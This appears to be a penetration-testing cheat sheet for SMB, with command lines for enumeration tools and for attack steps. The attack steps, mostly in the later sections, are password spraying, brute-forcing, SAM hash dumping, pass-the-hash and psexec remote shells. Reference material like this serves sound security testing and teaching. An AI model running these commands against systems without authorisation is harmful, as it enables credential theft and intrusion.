  # 📋 1. SMB Scanning and Enumeration with Nmap
`To check whether SMB ports (139 and 445) are open on the target machine and to identify any vulnerabilities:`

### 1.1 Run all SMB enumeration scripts
```bash
nmap -p 139,445 --script "smb-enum*" <TARGET_IP>
```

### 1.2 SMB Version and OS Detection
```bash
nmap -p 139,445 --script smb-os-discovery <TARGET_IP>
```
### 1.3 Checking for all SMB vulnerabilities (EternalBlue/MS17-010)
```bash
nmap -p 139,445 --script "smb-vuln*" <TARGET_IP>
```


# 🎯 2. Share List and Access (smbclient)

### 2.1 Viewing the share list without a password (Null Session)
```bash
smbclient -L //<TARGET_IP>/ -N
```
### 2.2 View the share list using a username and password
```bash
smbclient -L //<TARGET_IP>/ -U <USERNAME>
```
### 2.3 Connecting to a specific share (Anonymous)
```bash
smbclient //<TARGET_IP>/<SHARE_NAME> -N
```
### 2.4 Connected (Authenticated) to a specific share
```bash
smbclient //<TARGET_IP>/<SHARE_NAME> -U <USERNAME>
```
### 2.5 Forcing a connection using the legacy SMBv1 protocol
```bash
smbclient -N //<TARGET_IP>/<SHARE_NAME> --option="client min protocol"=LANMAN1
```
### 2.6 Commands within the smbclient shell:
```bash
• ls — list files and folders
• cd <folder> — change directory
• get <filename> — download a file
• put <filename> — upload a file
• mget * (with recurse ON and prompt OFF) — download all files at once
```

# 🔍3. Checking Permissions and Locating Files (smbmap)
`smbmap is highly effective for getting a quick overview of which shares have READ or WRITE permissions.`
### 3.1 Null Session Check
```bash
smbmap -H <TARGET_IP>
```
### 3.2 Check using a guest user
```bash
smbmap -H <TARGET_IP> -u guest
```
### 3.3 Check using a specific username and password
```bash
smbmap -H <TARGET_IP> -u <USERNAME> -p <PASSWORD>
```
### 3.4 List all files within the share recursively
```bash
smbmap -H <TARGET_IP> -u <USERNAME> -p <PASSWORD> -R
```


# 👑 4. Detailed Enumeration (enum4linux / enum4linux-ng)
`To retrieve complete information regarding users, groups, password policies, and shares:`

### 4.1 Enumerating all types of information
```bash
enum4linux -a <TARGET_IP>
```
### 4.2 Using the modern and faster version (enum4linux-ng)
```bash
enum4linux-ng -A <TARGET_IP>
```
# ⚡ 5. NetExec (formerly CrackMapExec) Commands
`NetExec is the most powerful tool for network enumeration, password spraying, and post-exploitation.`

### 5.1 View host and SMB version information
```bash
netexec smb <TARGET_IP>
```
### 5.2 Viewing the share list (Null Session and Authenticated)
```bash
netexec smb <TARGET_IP> -u '' -p '' --shares
netexec smb <TARGET_IP> -u <USER> -p <PASS> --shares
```
### 5.3 Enumerating domain or local users
```bash
netexec smb <TARGET_IP> -u <USER> -p <PASS> --users
```
### 5.4 RID Brute-forcing (discovering usernames)
```bash
netexec smb <TARGET_IP> -u guest -p '' --rid-brute
```
### 5.5 View password policy
```bash
netexec smb <TARGET_IP> -u <USER> -p <PASS> --pass-pol
```
### 5.6 Password Spraying
```bash
netexec smb <TARGET_IP> -u users.txt -p 'Password123!' --continue-on-success
```
### 5.7 Dumping the SAM hash (if Admin access is available)
```bash
netexec smb <TARGET_IP> -u <ADMIN_USER> -p <PASS> --sam
```
### 5.8 Pass-the-Hash (PtH) attack
```bash
netexec smb <TARGET_IP> -u Administrator -H <NTLM_HASH>
```
# 🔐 6. RPC Enumeration (rpcclient)
`Extracting system information using RPC (Remote Procedure Call) over SMB`

### 6.1 Connecting via a Null Session
```bash
rpcclient -U "" -N <TARGET_IP>
```
### 6.2 Internal commands
```bash
• srvinfo — Server information
• enumdomusers — List of domain users
• enumdomgroups — List of domain groups
• queryuser <RID> — Detailed information for a specific user
```
# 🛡️7. Impacket Tools (Remote Code Execution and Enumeration)
`Performing RCE and dumping using the Python-based Impacket toolkit`

### 7.1 Obtaining a remote shell (psexec and smbexec)
```bash
impacket-psexec <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
impacket-smbexec <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
```
### 7.2 Obtaining a shell via Pass-the-Hash
```bash
impacket-psexec -hashes :<NTLM_HASH> Administrator@<TARGET_IP>
```
### 7.3 Dumping users via the SAMR protocol
```bash
impacket-samrdump <DOMAIN>/<USER>:<PASS>@<TARGET_IP>
```
# 🚇8. Brute-force and Local Mounting

### 8.1 Brute-forcing passwords with Hydra
```bash
hydra -L users.txt -P passwords.txt smb://<TARGET_IP>
```
### 8.2 Mounting an SMB share on a Linux system
```bash
sudo mount -t cifs //<TARGET_IP>/<SHARE_NAME> /mnt/smb -o username=<USER>,password=<PASS>
```










